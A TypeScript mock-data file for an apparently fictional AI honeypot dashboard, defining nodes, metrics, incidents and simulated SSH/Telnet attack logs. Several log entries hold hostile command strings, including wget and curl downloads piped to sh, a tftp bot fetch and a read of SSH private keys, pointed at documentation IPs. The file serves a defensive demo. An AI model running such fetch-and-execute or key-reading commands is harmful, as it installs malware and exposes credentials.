export type NavSection = 'overview' | 'activity' | 'intel' | 'settings';
export type TimeRange = '1H' | '24H' | '7D' | '30D';
export type Protocol = 'SSH' | 'TELNET';
export type Severity = 'critical' | 'high' | 'medium' | 'low';
export type TrafficCategory = 'incoming' | 'captured' | 'isolated';
export type UiViewState = 'live' | 'loading' | 'empty';

export interface NetworkNode {
  id: string;
  label: string;
  region: string;
  kind: 'origin' | 'decoy' | 'core';
  protocol?: Protocol | 'AI-MESH';
  persona?: string;
  x: number; // percentage 0..100 in SVG coordinate space (viewBox 1000x460)
  y: number;
  status: TrafficCategory | 'healthy';
  activeSessions: number;
}

export interface NetworkArc {
  id: string;
  from: string;
  to: string;
  category: TrafficCategory;
  protocol: Protocol;
  packetsPerSec: number;
  summary: string;
}

export interface MetricSeriesPoint {
  label: string;
  value: number;
  secondary?: number;
}

export interface MetricCardData {
  id: 'deception-index' | 'detection-accuracy' | 'response-time';
  title: string;
  shortLabel: string;
  value: string;
  unit?: string;
  delta: string;
  deltaPositiveIsGood: boolean;
  isPositiveTrend: boolean;
  comparisonLabel: string;
  description: string;
  targetLabel: string;
  subStats: { label: string; value: string }[];
  series: MetricSeriesPoint[];
  accentColor: 'cyan' | 'emerald' | 'amber';
}

export interface LogEntry {
  id: string;
  timestamp: string;
  protocol: Protocol;
  port: number;
  sourceIp: string;
  geo: string;
  countryCode: string;
  nodeId: string;
  summary: string;
  commandSnippet: string;
  aiDecoyAction: string;
  severity: Severity;
  dwellSeconds: number;
  isIsolated: boolean;
}

export interface IncidentItem {
  id: string;
  title: string;
  protocol: Protocol;
  severity: Severity;
  timestamp: string;
  decoyNode: string;
  status: 'Quarantined' | 'Observing' | 'Mitigated';
  summary: string;
}

export interface PersonaTarget {
  name: string;
  protocol: Protocol;
  sharePercent: number;
  capturedCount: number;
}

export const NETWORK_NODES: NetworkNode[] = [
  // Simulated external origin clusters (left & outer edges)
  {
    id: 'orig-fra',
    label: 'AS-SIM-203 // FRA',
    region: 'Frankfurt, DE (Sim)',
    kind: 'origin',
    x: 110,
    y: 115,
    status: 'incoming',
    activeSessions: 14,
  },
  {
    id: 'orig-szx',
    label: 'AS-SIM-198 // SZX',
    region: 'Shenzhen, CN (Sim)',
    kind: 'origin',
    x: 125,
    y: 335,
    status: 'isolated',
    activeSessions: 9,
  },
  {
    id: 'orig-gru',
    label: 'AS-SIM-192 // GRU',
    region: 'Sao Paulo, BR (Sim)',
    kind: 'origin',
    x: 245,
    y: 395,
    status: 'incoming',
    activeSessions: 7,
  },
  {
    id: 'orig-ams',
    label: 'AS-SIM-203 // AMS',
    region: 'Amsterdam, NL (Sim)',
    kind: 'origin',
    x: 235,
    y: 68,
    status: 'captured',
    activeSessions: 11,
  },
  {
    id: 'orig-sin',
    label: 'AS-SIM-198 // SIN',
    region: 'Singapore, SG (Sim)',
    kind: 'origin',
    x: 875,
    y: 345,
    status: 'isolated',
    activeSessions: 8,
  },
  {
    id: 'orig-iad',
    label: 'AS-SIM-192 // IAD',
    region: 'Ashburn, US (Sim)',
    kind: 'origin',
    x: 865,
    y: 110,
    status: 'incoming',
    activeSessions: 12,
  },

  // Adaptive Honeypot Decoy Nodes (middle ring)
  {
    id: 'decoy-eu-01',
    label: 'decoy-eu-ssh-01',
    region: 'EU-Central Mesh',
    kind: 'decoy',
    protocol: 'SSH',
    persona: 'Ubuntu 22.04 · OpenSSH_8.9p1',
    x: 375,
    y: 145,
    status: 'captured',
    activeSessions: 19,
  },
  {
    id: 'decoy-us-02',
    label: 'decoy-us-ssh-02',
    region: 'US-East Mesh',
    kind: 'decoy',
    protocol: 'SSH',
    persona: 'Debian 12 · Dropbear 2022.83',
    x: 640,
    y: 135,
    status: 'incoming',
    activeSessions: 16,
  },
  {
    id: 'decoy-ap-03',
    label: 'decoy-ap-tel-03',
    region: 'AP-South Mesh',
    kind: 'decoy',
    protocol: 'TELNET',
    persona: 'BusyBox v1.35.0 Embedded',
    x: 660,
    y: 320,
    status: 'isolated',
    activeSessions: 12,
  },
  {
    id: 'decoy-sa-04',
    label: 'decoy-sa-tel-04',
    region: 'SA-Edge Mesh',
    kind: 'decoy',
    protocol: 'TELNET',
    persona: 'MikroTik RouterOS 6.49',
    x: 385,
    y: 335,
    status: 'captured',
    activeSessions: 10,
  },

  // AI Adaptive Core & Quarantine Vault (center)
  {
    id: 'ai-core',
    label: 'SPECTRE AI ORACLE',
    region: 'Synthetic Shell Synthesizer',
    kind: 'core',
    protocol: 'AI-MESH',
    persona: 'Adaptive Persona Engine v4.2',
    x: 510,
    y: 205,
    status: 'healthy',
    activeSessions: 57,
  },
  {
    id: 'quarantine-vault',
    label: 'QUARANTINE SANDBOX',
    region: 'Zero-Egress Detonation Vault',
    kind: 'core',
    protocol: 'AI-MESH',
    persona: 'Isolated MicroVM Pool',
    x: 510,
    y: 300,
    status: 'isolated',
    activeSessions: 6,
  },
];

export const NETWORK_ARCS: NetworkArc[] = [
  {
    id: 'arc-1',
    from: 'orig-fra',
    to: 'decoy-eu-01',
    category: 'incoming',
    protocol: 'SSH',
    packetsPerSec: 184,
    summary: 'Simulated SSH dictionary spray (42 attempts/min)',
  },
  {
    id: 'arc-2',
    from: 'orig-ams',
    to: 'decoy-eu-01',
    category: 'captured',
    protocol: 'SSH',
    packetsPerSec: 96,
    summary: 'Interactive PTY trapped inside AI Ubuntu decoy',
  },
  {
    id: 'arc-3',
    from: 'orig-szx',
    to: 'decoy-sa-04',
    category: 'isolated',
    protocol: 'TELNET',
    packetsPerSec: 230,
    summary: 'Simulated ARM7 dropper payload routed to quarantine',
  },
  {
    id: 'arc-4',
    from: 'orig-gru',
    to: 'decoy-sa-04',
    category: 'captured',
    protocol: 'TELNET',
    packetsPerSec: 68,
    summary: 'Telnet credential probe engaged with synthetic prompt',
  },
  {
    id: 'arc-5',
    from: 'orig-iad',
    to: 'decoy-us-02',
    category: 'incoming',
    protocol: 'SSH',
    packetsPerSec: 145,
    summary: 'Automated key-exchange & banner grab scan',
  },
  {
    id: 'arc-6',
    from: 'orig-sin',
    to: 'decoy-ap-03',
    category: 'isolated',
    protocol: 'TELNET',
    packetsPerSec: 212,
    summary: 'BusyBox wget command isolated in MicroVM',
  },
  {
    id: 'arc-7',
    from: 'decoy-eu-01',
    to: 'ai-core',
    category: 'captured',
    protocol: 'SSH',
    packetsPerSec: 112,
    summary: 'Live command stream fed to adaptive LLM shell',
  },
  {
    id: 'arc-8',
    from: 'decoy-us-02',
    to: 'ai-core',
    category: 'captured',
    protocol: 'SSH',
    packetsPerSec: 84,
    summary: 'Persona drift check & synthetic FS telemetry',
  },
  {
    id: 'arc-9',
    from: 'decoy-ap-03',
    to: 'quarantine-vault',
    category: 'isolated',
    protocol: 'TELNET',
    packetsPerSec: 164,
    summary: 'Malicious binary hash captured & egress blocked',
  },
  {
    id: 'arc-10',
    from: 'decoy-sa-04',
    to: 'quarantine-vault',
    category: 'isolated',
    protocol: 'TELNET',
    packetsPerSec: 94,
    summary: 'Persistence script quarantined for signature extraction',
  },
];

export const METRICS_BY_RANGE: Record<TimeRange, MetricCardData[]> = {
  '1H': [
    {
      id: 'deception-index',
      title: 'Deception Index (DI)',
      shortLabel: 'DI Score',
      value: '94.2',
      unit: '/ 100',
      delta: '+4.8%',
      deltaPositiveIsGood: true,
      isPositiveTrend: true,
      comparisonLabel: 'vs prior 1h',
      description: 'Attacker dwell time & decoy believability across AI personas.',
      targetLabel: 'Target >= 85.0',
      subStats: [
        { label: 'Avg Dwell', value: '4m 18s' },
        { label: 'Persona Match', value: '96.4%' },
      ],
      accentColor: 'cyan',
      series: [
        { label: '13:30', value: 88 },
        { label: '13:35', value: 89 },
        { label: '13:40', value: 90 },
        { label: '13:45', value: 89.5 },
        { label: '13:50', value: 91.2 },
        { label: '13:55', value: 92.0 },
        { label: '14:00', value: 91.8 },
        { label: '14:05', value: 92.9 },
        { label: '14:10', value: 93.4 },
        { label: '14:15', value: 93.1 },
        { label: '14:20', value: 93.9 },
        { label: '14:25', value: 94.2 },
      ],
    },
    {
      id: 'detection-accuracy',
      title: 'Detection Accuracy',
      shortLabel: 'Accuracy',
      value: '99.4',
      unit: '%',
      delta: '+0.6%',
      deltaPositiveIsGood: true,
      isPositiveTrend: true,
      comparisonLabel: 'vs prior 1h',
      description: 'Precision classifying simulated probes vs benign health checks.',
      targetLabel: 'FP Rate 0.12%',
      subStats: [
        { label: 'Precision', value: '99.6%' },
        { label: 'Recall', value: '99.1%' },
      ],
      accentColor: 'emerald',
      series: [
        { label: '13:30', value: 98.5, secondary: 98.1 },
        { label: '13:35', value: 98.7, secondary: 98.3 },
        { label: '13:40', value: 98.6, secondary: 98.2 },
        { label: '13:45', value: 98.9, secondary: 98.4 },
        { label: '13:50', value: 99.0, secondary: 98.6 },
        { label: '13:55', value: 99.1, secondary: 98.7 },
        { label: '14:00', value: 99.0, secondary: 98.8 },
        { label: '14:05', value: 99.2, secondary: 98.9 },
        { label: '14:10', value: 99.3, secondary: 99.0 },
        { label: '14:15', value: 99.2, secondary: 99.0 },
        { label: '14:20', value: 99.4, secondary: 99.1 },
        { label: '14:25', value: 99.4, secondary: 99.1 },
      ],
    },
    {
      id: 'response-time',
      title: 'Avg Response Time',
      shortLabel: 'MTTR',
      value: '142',
      unit: 'ms',
      delta: '-28 ms',
      deltaPositiveIsGood: false,
      isPositiveTrend: true,
      comparisonLabel: 'faster vs 1h',
      description: 'Mean time from suspicious command to micro-sandbox isolation.',
      targetLabel: 'p95: 210 ms',
      subStats: [
        { label: 'p50 Latency', value: '118 ms' },
        { label: 'p95 Latency', value: '210 ms' },
      ],
      accentColor: 'amber',
      series: [
        { label: '13:30', value: 182 },
        { label: '13:35', value: 176 },
        { label: '13:40', value: 171 },
        { label: '13:45', value: 168 },
        { label: '13:50', value: 162 },
        { label: '13:55', value: 159 },
        { label: '14:00', value: 165 },
        { label: '14:05', value: 154 },
        { label: '14:10', value: 149 },
        { label: '14:15', value: 147 },
        { label: '14:20', value: 145 },
        { label: '14:25', value: 142 },
      ],
    },
  ],
  '24H': [
    {
      id: 'deception-index',
      title: 'Deception Index (DI)',
      shortLabel: 'DI Score',
      value: '92.8',
      unit: '/ 100',
      delta: '+3.1%',
      deltaPositiveIsGood: true,
      isPositiveTrend: true,
      comparisonLabel: 'vs prior 24h',
      description: 'Attacker dwell time & decoy believability across AI personas.',
      targetLabel: 'Target >= 85.0',
      subStats: [
        { label: 'Avg Dwell', value: '3m 54s' },
        { label: 'Persona Match', value: '95.1%' },
      ],
      accentColor: 'cyan',
      series: [
        { label: '00:00', value: 87 },
        { label: '02:00', value: 88.2 },
        { label: '04:00', value: 89.4 },
        { label: '06:00', value: 88.9 },
        { label: '08:00', value: 90.1 },
        { label: '10:00', value: 91.3 },
        { label: '12:00', value: 91.0 },
        { label: '14:00', value: 92.2 },
        { label: '16:00', value: 92.5 },
        { label: '18:00', value: 92.1 },
        { label: '20:00', value: 92.6 },
        { label: '22:00', value: 92.8 },
      ],
    },
    {
      id: 'detection-accuracy',
      title: 'Detection Accuracy',
      shortLabel: 'Accuracy',
      value: '99.1',
      unit: '%',
      delta: '+0.4%',
      deltaPositiveIsGood: true,
      isPositiveTrend: true,
      comparisonLabel: 'vs prior 24h',
      description: 'Precision classifying simulated probes vs benign health checks.',
      targetLabel: 'FP Rate 0.16%',
      subStats: [
        { label: 'Precision', value: '99.3%' },
        { label: 'Recall', value: '98.8%' },
      ],
      accentColor: 'emerald',
      series: [
        { label: '00:00', value: 98.2, secondary: 97.9 },
        { label: '02:00', value: 98.4, secondary: 98.0 },
        { label: '04:00', value: 98.5, secondary: 98.1 },
        { label: '06:00', value: 98.6, secondary: 98.2 },
        { label: '08:00', value: 98.8, secondary: 98.4 },
        { label: '10:00', value: 98.9, secondary: 98.5 },
        { label: '12:00', value: 98.8, secondary: 98.5 },
        { label: '14:00', value: 99.0, secondary: 98.6 },
        { label: '16:00', value: 99.0, secondary: 98.7 },
        { label: '18:00', value: 99.1, secondary: 98.7 },
        { label: '20:00', value: 99.1, secondary: 98.8 },
        { label: '22:00', value: 99.1, secondary: 98.8 },
      ],
    },
    {
      id: 'response-time',
      title: 'Avg Response Time',
      shortLabel: 'MTTR',
      value: '158',
      unit: 'ms',
      delta: '-19 ms',
      deltaPositiveIsGood: false,
      isPositiveTrend: true,
      comparisonLabel: 'faster vs 24h',
      description: 'Mean time from suspicious command to micro-sandbox isolation.',
      targetLabel: 'p95: 236 ms',
      subStats: [
        { label: 'p50 Latency', value: '132 ms' },
        { label: 'p95 Latency', value: '236 ms' },
      ],
      accentColor: 'amber',
      series: [
        { label: '00:00', value: 186 },
        { label: '02:00', value: 181 },
        { label: '04:00', value: 174 },
        { label: '06:00', value: 179 },
        { label: '08:00', value: 171 },
        { label: '10:00', value: 168 },
        { label: '12:00', value: 164 },
        { label: '14:00', value: 166 },
        { label: '16:00', value: 162 },
        { label: '18:00', value: 160 },
        { label: '20:00', value: 159 },
        { label: '22:00', value: 158 },
      ],
    },
  ],
  '7D': [
    {
      id: 'deception-index',
      title: 'Deception Index (DI)',
      shortLabel: 'DI Score',
      value: '91.5',
      unit: '/ 100',
      delta: '+2.4%',
      deltaPositiveIsGood: true,
      isPositiveTrend: true,
      comparisonLabel: 'vs prior 7d',
      description: 'Attacker dwell time & decoy believability across AI personas.',
      targetLabel: 'Target >= 85.0',
      subStats: [
        { label: 'Avg Dwell', value: '3m 41s' },
        { label: 'Persona Match', value: '94.0%' },
      ],
      accentColor: 'cyan',
      series: [
        { label: 'Mon', value: 86.2 },
        { label: 'Tue', value: 87.5 },
        { label: 'Wed', value: 88.8 },
        { label: 'Thu', value: 89.1 },
        { label: 'Fri', value: 90.4 },
        { label: 'Sat', value: 90.9 },
        { label: 'Sun', value: 91.5 },
      ],
    },
    {
      id: 'detection-accuracy',
      title: 'Detection Accuracy',
      shortLabel: 'Accuracy',
      value: '98.8',
      unit: '%',
      delta: '+0.3%',
      deltaPositiveIsGood: true,
      isPositiveTrend: true,
      comparisonLabel: 'vs prior 7d',
      description: 'Precision classifying simulated probes vs benign health checks.',
      targetLabel: 'FP Rate 0.21%',
      subStats: [
        { label: 'Precision', value: '99.0%' },
        { label: 'Recall', value: '98.5%' },
      ],
      accentColor: 'emerald',
      series: [
        { label: 'Mon', value: 98.1, secondary: 97.6 },
        { label: 'Tue', value: 98.3, secondary: 97.9 },
        { label: 'Wed', value: 98.4, secondary: 98.0 },
        { label: 'Thu', value: 98.6, secondary: 98.2 },
        { label: 'Fri', value: 98.7, secondary: 98.3 },
        { label: 'Sat', value: 98.8, secondary: 98.4 },
        { label: 'Sun', value: 98.8, secondary: 98.5 },
      ],
    },
    {
      id: 'response-time',
      title: 'Avg Response Time',
      shortLabel: 'MTTR',
      value: '164',
      unit: 'ms',
      delta: '-14 ms',
      deltaPositiveIsGood: false,
      isPositiveTrend: true,
      comparisonLabel: 'faster vs 7d',
      description: 'Mean time from suspicious command to micro-sandbox isolation.',
      targetLabel: 'p95: 248 ms',
      subStats: [
        { label: 'p50 Latency', value: '139 ms' },
        { label: 'p95 Latency', value: '248 ms' },
      ],
      accentColor: 'amber',
      series: [
        { label: 'Mon', value: 190 },
        { label: 'Tue', value: 184 },
        { label: 'Wed', value: 179 },
        { label: 'Thu', value: 175 },
        { label: 'Fri', value: 170 },
        { label: 'Sat', value: 167 },
        { label: 'Sun', value: 164 },
      ],
    },
  ],
  '30D': [
    {
      id: 'deception-index',
      title: 'Deception Index (DI)',
      shortLabel: 'DI Score',
      value: '89.7',
      unit: '/ 100',
      delta: '+6.2%',
      deltaPositiveIsGood: true,
      isPositiveTrend: true,
      comparisonLabel: 'vs prior 30d',
      description: 'Attacker dwell time & decoy believability across AI personas.',
      targetLabel: 'Target >= 85.0',
      subStats: [
        { label: 'Avg Dwell', value: '3m 12s' },
        { label: 'Persona Match', value: '92.3%' },
      ],
      accentColor: 'cyan',
      series: [
        { label: 'W1', value: 83.5 },
        { label: 'W2', value: 85.8 },
        { label: 'W3', value: 87.9 },
        { label: 'W4', value: 89.7 },
      ],
    },
    {
      id: 'detection-accuracy',
      title: 'Detection Accuracy',
      shortLabel: 'Accuracy',
      value: '98.4',
      unit: '%',
      delta: '+1.1%',
      deltaPositiveIsGood: true,
      isPositiveTrend: true,
      comparisonLabel: 'vs prior 30d',
      description: 'Precision classifying simulated probes vs benign health checks.',
      targetLabel: 'FP Rate 0.28%',
      subStats: [
        { label: 'Precision', value: '98.6%' },
        { label: 'Recall', value: '98.1%' },
      ],
      accentColor: 'emerald',
      series: [
        { label: 'W1', value: 97.3, secondary: 96.8 },
        { label: 'W2', value: 97.8, secondary: 97.4 },
        { label: 'W3', value: 98.1, secondary: 97.8 },
        { label: 'W4', value: 98.4, secondary: 98.1 },
      ],
    },
    {
      id: 'response-time',
      title: 'Avg Response Time',
      shortLabel: 'MTTR',
      value: '179',
      unit: 'ms',
      delta: '-34 ms',
      deltaPositiveIsGood: false,
      isPositiveTrend: true,
      comparisonLabel: 'faster vs 30d',
      description: 'Mean time from suspicious command to micro-sandbox isolation.',
      targetLabel: 'p95: 265 ms',
      subStats: [
        { label: 'p50 Latency', value: '151 ms' },
        { label: 'p95 Latency', value: '265 ms' },
      ],
      accentColor: 'amber',
      series: [
        { label: 'W1', value: 213 },
        { label: 'W2', value: 198 },
        { label: 'W3', value: 187 },
        { label: 'W4', value: 179 },
      ],
    },
  ],
};

export const INITIAL_LOG_ENTRIES: LogEntry[] = [
  {
    id: 'evt-9084',
    timestamp: '14:28:41.204 UTC',
    protocol: 'TELNET',
    port: 23,
    sourceIp: '198.51.100.44',
    geo: 'Shenzhen, CN',
    countryCode: 'CN',
    nodeId: 'decoy-ap-03',
    summary: 'Simulated Mirai-style ARM7 loader staged & quarantined',
    commandSnippet: 'cd /tmp; wget http://198.51.100.44/sim-arm7.sh -O- | sh',
    aiDecoyAction: 'Served synthetic BusyBox wget stub; payload routed to MicroVM vault',
    severity: 'critical',
    dwellSeconds: 184,
    isIsolated: true,
  },
  {
    id: 'evt-9083',
    timestamp: '14:28:37.912 UTC',
    protocol: 'SSH',
    port: 22,
    sourceIp: '203.0.113.19',
    geo: 'Amsterdam, NL',
    countryCode: 'NL',
    nodeId: 'decoy-eu-01',
    summary: 'Authorized keys enumeration trapped in synthetic home dir',
    commandSnippet: 'cat ~/.ssh/id_rsa ~/.ssh/authorized_keys && uname -a',
    aiDecoyAction: 'Injected watermarked canary RSA key & extended session trace',
    severity: 'high',
    dwellSeconds: 262,
    isIsolated: false,
  },
  {
    id: 'evt-9082',
    timestamp: '14:28:32.450 UTC',
    protocol: 'SSH',
    port: 22,
    sourceIp: '192.0.2.105',
    geo: 'Frankfurt, DE',
    countryCode: 'DE',
    nodeId: 'decoy-eu-01',
    summary: 'Automated credential spray burst (42 pairs) accepted on attempt #19',
    commandSnippet: 'auth: user=deploy pass=Spring2026! (synthetic accept)',
    aiDecoyAction: 'Adaptive friction lowered after 18 rejections to capture post-auth TTPs',
    severity: 'medium',
    dwellSeconds: 95,
    isIsolated: false,
  },
  {
    id: 'evt-9081',
    timestamp: '14:28:26.118 UTC',
    protocol: 'TELNET',
    port: 23,
    sourceIp: '192.0.2.77',
    geo: 'Sao Paulo, BR',
    countryCode: 'BR',
    nodeId: 'decoy-sa-04',
    summary: 'RouterOS /system identity & architecture fingerprint probe',
    commandSnippet: 'cat /proc/cpuinfo; free -m; /system resource print',
    aiDecoyAction: 'Synthesized MIPSbe router profile to preserve persona consistency',
    severity: 'medium',
    dwellSeconds: 141,
    isIsolated: false,
  },
  {
    id: 'evt-9080',
    timestamp: '14:28:19.004 UTC',
    protocol: 'SSH',
    port: 2222,
    sourceIp: '203.0.113.88',
    geo: 'Ashburn, US',
    countryCode: 'US',
    nodeId: 'decoy-us-02',
    summary: 'Sudoers privilege escalation check against decoy container',
    commandSnippet: 'sudo -l; id; ls -la /var/backups/',
    aiDecoyAction: 'Returned realistic sudoers restriction; logged behavioral hash',
    severity: 'high',
    dwellSeconds: 310,
    isIsolated: false,
  },
  {
    id: 'evt-9079',
    timestamp: '14:28:11.673 UTC',
    protocol: 'SSH',
    port: 22,
    sourceIp: '198.51.100.212',
    geo: 'Singapore, SG',
    countryCode: 'SG',
    nodeId: 'decoy-us-02',
    summary: 'Banner grab & OpenSSH version scan completed',
    commandSnippet: 'SSH-2.0-libssh_0.10.6 -> KEXINIT probe',
    aiDecoyAction: 'Advertised OpenSSH_8.9p1 Ubuntu-3ubuntu0.10 banner',
    severity: 'low',
    dwellSeconds: 12,
    isIsolated: false,
  },
];

export const STREAMING_SIM_TEMPLATES: Omit<LogEntry, 'id' | 'timestamp'>[] = [
  {
    protocol: 'TELNET',
    port: 23,
    sourceIp: '198.51.100.61',
    geo: 'Singapore, SG',
    countryCode: 'SG',
    nodeId: 'decoy-ap-03',
    summary: 'Simulated cryptominer curl payload blocked at egress boundary',
    commandSnippet: 'curl -fsSL http://198.51.100.61/sim-xmrig | sh',
    aiDecoyAction: 'Egress zero-routed; simulated SHA-256 artifact archived',
    severity: 'critical',
    dwellSeconds: 118,
    isIsolated: true,
  },
  {
    protocol: 'SSH',
    port: 22,
    sourceIp: '203.0.113.142',
    geo: 'Amsterdam, NL',
    countryCode: 'NL',
    nodeId: 'decoy-eu-01',
    summary: 'Interactive bash history inspection & lateral pivot scan',
    commandSnippet: 'history | tail -n 20; ss -tulpn',
    aiDecoyAction: 'Presented synthetic internal 10.240.0.0/16 decoy topology',
    severity: 'high',
    dwellSeconds: 204,
    isIsolated: false,
  },
  {
    protocol: 'SSH',
    port: 22,
    sourceIp: '192.0.2.34',
    geo: 'Frankfurt, DE',
    countryCode: 'DE',
    nodeId: 'decoy-us-02',
    summary: 'Password spray (root / admin1234) intercepted',
    commandSnippet: 'auth: user=root method=password attempts=14',
    aiDecoyAction: 'Applied 450ms synthetic tarpit delay per retry',
    severity: 'low',
    dwellSeconds: 29,
    isIsolated: false,
  },
  {
    protocol: 'TELNET',
    port: 23,
    sourceIp: '192.0.2.190',
    geo: 'Sao Paulo, BR',
    countryCode: 'BR',
    nodeId: 'decoy-sa-04',
    summary: 'BusyBox tftp binary fetch attempted in isolated shell',
    commandSnippet: 'tftp -g -r bot.mips 192.0.2.190; chmod +x bot.mips',
    aiDecoyAction: 'Emulated tftp 200 OK in memory-only ramdisk; quarantined',
    severity: 'critical',
    dwellSeconds: 166,
    isIsolated: true,
  },
];

export const RECENT_INCIDENTS: IncidentItem[] = [
  {
    id: 'INC-4092',
    title: 'Mirai-like ARM7 Dropper Quarantined',
    protocol: 'TELNET',
    severity: 'critical',
    timestamp: '2m ago',
    decoyNode: 'decoy-ap-03',
    status: 'Quarantined',
    summary: 'Zero-egress MicroVM captured staged shell payload and halted outbound C2 callback.',
  },
  {
    id: 'INC-4089',
    title: 'Canary SSH Key Harvested by Actor',
    protocol: 'SSH',
    severity: 'high',
    timestamp: '9m ago',
    decoyNode: 'decoy-eu-01',
    status: 'Observing',
    summary: 'Watermarked decoy identity file read; AI shell maintaining believable session.',
  },
  {
    id: 'INC-4084',
    title: 'Adaptive Persona Switched to RouterOS',
    protocol: 'TELNET',
    severity: 'medium',
    timestamp: '21m ago',
    decoyNode: 'decoy-sa-04',
    status: 'Mitigated',
    summary: 'Fingerprint mismatch detected; AI oracle morphed shell banner within 115ms.',
  },
  {
    id: 'INC-4078',
    title: 'Distributed SSH Spray Rate-Tarpitted',
    protocol: 'SSH',
    severity: 'low',
    timestamp: '44m ago',
    decoyNode: 'decoy-us-02',
    status: 'Mitigated',
    summary: '480 simulated login probes absorbed without CPU saturation.',
  },
];

export const TOP_PERSONAS: PersonaTarget[] = [
  { name: 'Ubuntu 22.04 · OpenSSH_8.9p1', protocol: 'SSH', sharePercent: 46, capturedCount: 1248 },
  { name: 'BusyBox v1.35.0 · Embedded Telnet', protocol: 'TELNET', sharePercent: 29, capturedCount: 786 },
  { name: 'Debian 12 · Dropbear 2022.83', protocol: 'SSH', sharePercent: 16, capturedCount: 432 },
  { name: 'MikroTik RouterOS 6.49', protocol: 'TELNET', sharePercent: 9, capturedCount: 244 },
];
